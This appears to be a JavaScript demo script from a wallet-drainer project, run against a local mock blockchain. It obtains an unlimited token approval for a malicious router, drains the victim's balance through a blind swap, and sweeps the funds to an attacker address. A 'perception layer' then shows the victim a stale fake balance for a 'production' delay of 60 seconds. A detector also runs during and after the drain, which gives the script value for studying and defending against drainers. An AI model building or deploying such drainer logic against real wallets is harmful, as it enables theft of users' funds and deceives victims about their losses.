// End-to-end drain demo on the local mock chain. Prints the full tx sequence,
// the nonce fingerprint, the perception-layer timeline, and runs the detector
// both while the drain tx is pending and after it lands.
import { writeFile, mkdir } from 'node:fs/promises';
import { fileURLToPath } from 'node:url';
import { dirname, join } from 'node:path';
import { startServer } from '../mock-chain/server.mjs';
import { ADDR } from '../mock-chain/chain.mjs';
import { JsonRpcProvider } from '../extension/core/provider.mjs';
import { WalletDrainer, FakeBalanceView } from '../extension/core/drainer-core.mjs';
import { runDetection, printFindings } from '../detection/detect.mjs';
import { SEL, MAX_UINT256, encodeCall } from '../extension/core/abi.mjs';

const HERE = dirname(fileURLToPath(import.meta.url));
const OUT = join(HERE, '..', 'out');

const LABEL = {
  [ADDR.victim]: 'victim', [ADDR.attacker]: 'attacker', [ADDR.pool]: 'pool',
  [ADDR.router]: 'router', [ADDR.token]: 'USDX',
};
const SEL_NAME = Object.fromEntries(Object.entries(SEL).map(([k, v]) => [v, k]));

function parseArgs(argv) {
  const out = { port: 8545, perceptionDelay: 3000 };
  for (let i = 2; i < argv.length; i++) {
    const m = argv[i].match(/^--([\w-]+)(?:=(.*))?$/);
    if (!m) continue;
    const val = m[2] ?? argv[++i];
    if (m[1] === 'port') out.port = Number(val);
    if (m[1] === 'perception-delay') out.perceptionDelay = Number(val);
  }
  return out;
}

const tokenAmt = (v) => (Number(v) / 1e18).toLocaleString('en-US', { maximumFractionDigits: 2 });
const gwei = (v) => (Number(v) / 1e9).toFixed(2);
const eth = (v) => (Number(v) / 1e18).toFixed(8);
const short = (h) => (h ? h.slice(0, 10) + '…' + h.slice(-6) : '-');
const line = (n = 78, ch = '─') => console.log(ch.repeat(n));

async function main() {
  const args = parseArgs(process.argv);
  const srv = startServer({ port: args.port });
  await srv.ready;
  const { chain, url } = srv;
  const provider = new JsonRpcProvider(url);

  console.log(`mock chain   ${url}   chainId=31337   (127.0.0.1 only)`);
  line();

  const drainer = new WalletDrainer(provider, {
    token: ADDR.token, router: ADDR.router, pool: ADDR.pool, attacker: ADDR.attacker,
  });

  // ── 1. wallet connect: record address + nonce baseline ──────────────────
  const session = await drainer.connect();
  console.log(`[connect] victim=${session.victim}  nonceBaseline=${session.nonceStart}  chainId=${session.chainId}`);

  // ── 2. victim approves the (malicious) router from the dapp ─────────────
  const approveData = encodeCall(SEL.approve, ADDR.router, MAX_UINT256);
  const approveHash = chain.userApprove(ADDR.router, MAX_UINT256);
  await drainer.observeTransaction({
    action: 'user-approve', hash: approveHash, from: ADDR.victim,
    to: ADDR.token, nonce: 0, data: approveData,
  });
  const pre = await drainer.inspect();
  console.log(`[approve] tx=${short(approveHash)}  allowance=${tokenAmt(pre.allowance)} USDX (unlimited)  balance=${tokenAmt(pre.balance)} USDX`);

  // ── 3. blind swap, with mempool inspection while pending ────────────────
  const detectCfg = {
    victim: ADDR.victim, token: ADDR.token, router: ADDR.router, pool: ADDR.pool,
    knownContracts: [ADDR.token, ADDR.router],
    expectedBalance: pre.balance.toString(),
  };
  let pendingDetection = null;
  chain.pause(); // hold the tx in the mempool so detection can see it
  const drain = await drainer.executeDrain({
    onPending: async () => {
      console.log('\n[detector @ pending] mempool inspection before the tx mines:');
      pendingDetection = await runDetection(provider, detectCfg);
      printFindings(pendingDetection);
      chain.resume();
    },
  });
  console.log(`\n[drain] blind-swap tx=${short(drain.hash)}  nonce=${drain.plan.nonce}  ` +
    `moved ${tokenAmt(drain.plan.amountIn)} USDX -> pool`);

  // ── 4. sweep pool -> attacker EOA ───────────────────────────────────────
  const sweep = await drainer.sweepPool();
  console.log(`[sweep] pool tx=${short(sweep.hash)}  nonce=${sweep.entry.nonce}  ` +
    `${tokenAmt(sweep.entry.amount)} USDX -> attacker`);

  // ── 5. perception layer: stale balance for `delayMs` ────────────────────
  const view = new FakeBalanceView({ balanceAtConnect: pre.balance, delayMs: args.perceptionDelay });
  const drainAt = drain.entry.minedAt ?? Date.now();
  view.markDrained(drainAt);
  const timeline = [0, Math.floor(args.perceptionDelay * 0.9), args.perceptionDelay + 50].map((off) => {
    const v = view.visible(drainAt + off);
    return { offsetMs: off, shown: tokenAmt(v.balance) + ' USDX', label: v.label, stale: v.stale };
  });

  // ── 6. detection after the fact ────────────────────────────────────────
  const postDetection = await runDetection(provider, detectCfg);
  const final = await drainer.inspect();

  // ── report ─────────────────────────────────────────────────────────────
  line();
  console.log('TX SEQUENCE (on-chain order)');
  line();
  console.log(
    '#  action        hash          nonce  from      -> to        selector   block  gasUsed  gas(gwei)  fee(ETH)     status'
  );
  drainer.txLedger.forEach((t, i) => {
    console.log(
      `${String(i + 1).padEnd(2)} ${t.action.padEnd(13)} ${short(t.hash).padEnd(13)} ` +
      `${String(t.nonce).padEnd(6)} ${(LABEL[t.from] || t.from).padEnd(9)} -> ${(LABEL[t.to] || t.to).padEnd(10)} ` +
      `${(SEL_NAME[(t.data || '0x').slice(0, 10)] || '—').padEnd(10)} ${String(t.blockNumber).padEnd(6)} ` +
      `${String(t.gasUsed).padEnd(8)} ${gwei(t.feeWei / t.gasUsed).padEnd(10)} ${eth(t.feeWei).padEnd(12)} ${t.status}`
    );
  });
  line();
  console.log(`total gas paid: ${eth(drainer.totalFeesWei())} ETH`);

  console.log('\nNONCE FINGERPRINT');
  const pattern = drainer.noncePattern();
  for (const r of pattern.rows) {
    console.log(`  nonce ${r.nonce}  ΔfromConnect=${r.deltaFromConnect}  ${r.gapToPrevMs == null ? '' : `gap=${r.gapToPrevMs}ms`}  ${r.action}`);
  }
  console.log(`  contiguous=${pattern.contiguous}  → approve then spend at m+1 within tens of ms is not human-paced`);

  console.log('\nPERCEPTION LAYER (fake balance page, production delay 60000ms)');
  for (const t of timeline) {
    console.log(`  t+${String(t.offsetMs).padStart(5)}ms  shows ${t.shown.padStart(14)}   [${t.label}]${t.stale ? '  ← stale cache' : ''}`);
  }
  console.log(`  on-chain truth right after drain: ${tokenAmt(final.balance)} USDX`);

  console.log('\nBALANCES');
  console.log(`  victim  ${tokenAmt(pre.balance)} -> ${tokenAmt(final.balance)} USDX`);
  console.log(`  pool    ${tokenAmt(BigInt(0))} -> ${tokenAmt(sweep.entry.amount)} -> 0 USDX`);
  console.log(`  attacker 0 -> ${tokenAmt(sweep.entry.amount)} USDX`);

  console.log('\nDETECTOR @ POST-DRAIN');
  printFindings(postDetection);

  const seq = {
    generatedAt: new Date().toISOString(),
    note: 'Local mock chain only. Addresses and token are fictional.',
    session,
    approval: { hash: approveHash, data: approveData, allowance: pre.allowance.toString() },
    drain: {
      hash: drain.hash,
      plan: { ...drain.plan, data: undefined },
      amountIn: drain.plan.amountIn.toString(),
      receiptBlock: drain.entry.blockNumber,
    },
    sweep: {
      hash: sweep.hash,
      amount: sweep.entry.amount.toString(),
      receiptBlock: sweep.entry.blockNumber,
    },
    txSequence: drainer.txLedger,
    balances: {
      before: { victim: pre.balance.toString(), pool: '0', attacker: '0' },
      afterDrain: { victim: '0', pool: drain.plan.amountIn.toString(), attacker: '0' },
      afterSweep: { victim: '0', pool: '0', attacker: sweep.entry.amount.toString() },
    },
    noncePattern: pattern,
    perception: { delayMs: args.perceptionDelay, timeline },
    detection: { pending: pendingDetection, post: postDetection },
    gas: { totalFeeWei: drainer.totalFeesWei().toString(), totalFeeEth: eth(drainer.totalFeesWei()) },
  };

  await mkdir(OUT, { recursive: true });
  await writeFile(join(OUT, 'tx-sequence.json'), JSON.stringify(seq, (_k, v) => (typeof v === 'bigint' ? v.toString() : v), 2));
  await writeFile(join(OUT, 'tx-sequence.txt'), renderText(seq));
  console.log(`\nwrote ${join(OUT, 'tx-sequence.json')}`);
  console.log(`wrote ${join(OUT, 'tx-sequence.txt')}`);

  await srv.close();
}

function renderText(seq) {
  const lines = [];
  lines.push(`t17 drain demo — ${seq.generatedAt}`);
  lines.push(`session: victim=${seq.session.victim} nonceBaseline=${seq.session.nonceStart}`);
  lines.push('');
  lines.push('tx sequence:');
  for (const t of seq.txSequence) {
    lines.push(`  ${t.action}  nonce=${t.nonce}  ${t.from} -> ${t.to}  gasUsed=${t.gasUsed}  feeWei=${t.feeWei}  block=${t.blockNumber}  ${t.status}`);
  }
  lines.push('');
  lines.push('perception timeline:');
  for (const t of seq.perception.timeline) lines.push(`  t+${t.offsetMs}ms  ${t.shown}  [${t.label}]`);
  lines.push('');
  lines.push('detection findings:');
  for (const f of seq.detection.post.findings) lines.push(`  [${f.severity}] ${f.code}: ${f.title}`);
  return lines.join('\n') + '\n';
}

main().catch((e) => { console.error('demo failed:', e); process.exit(1); });
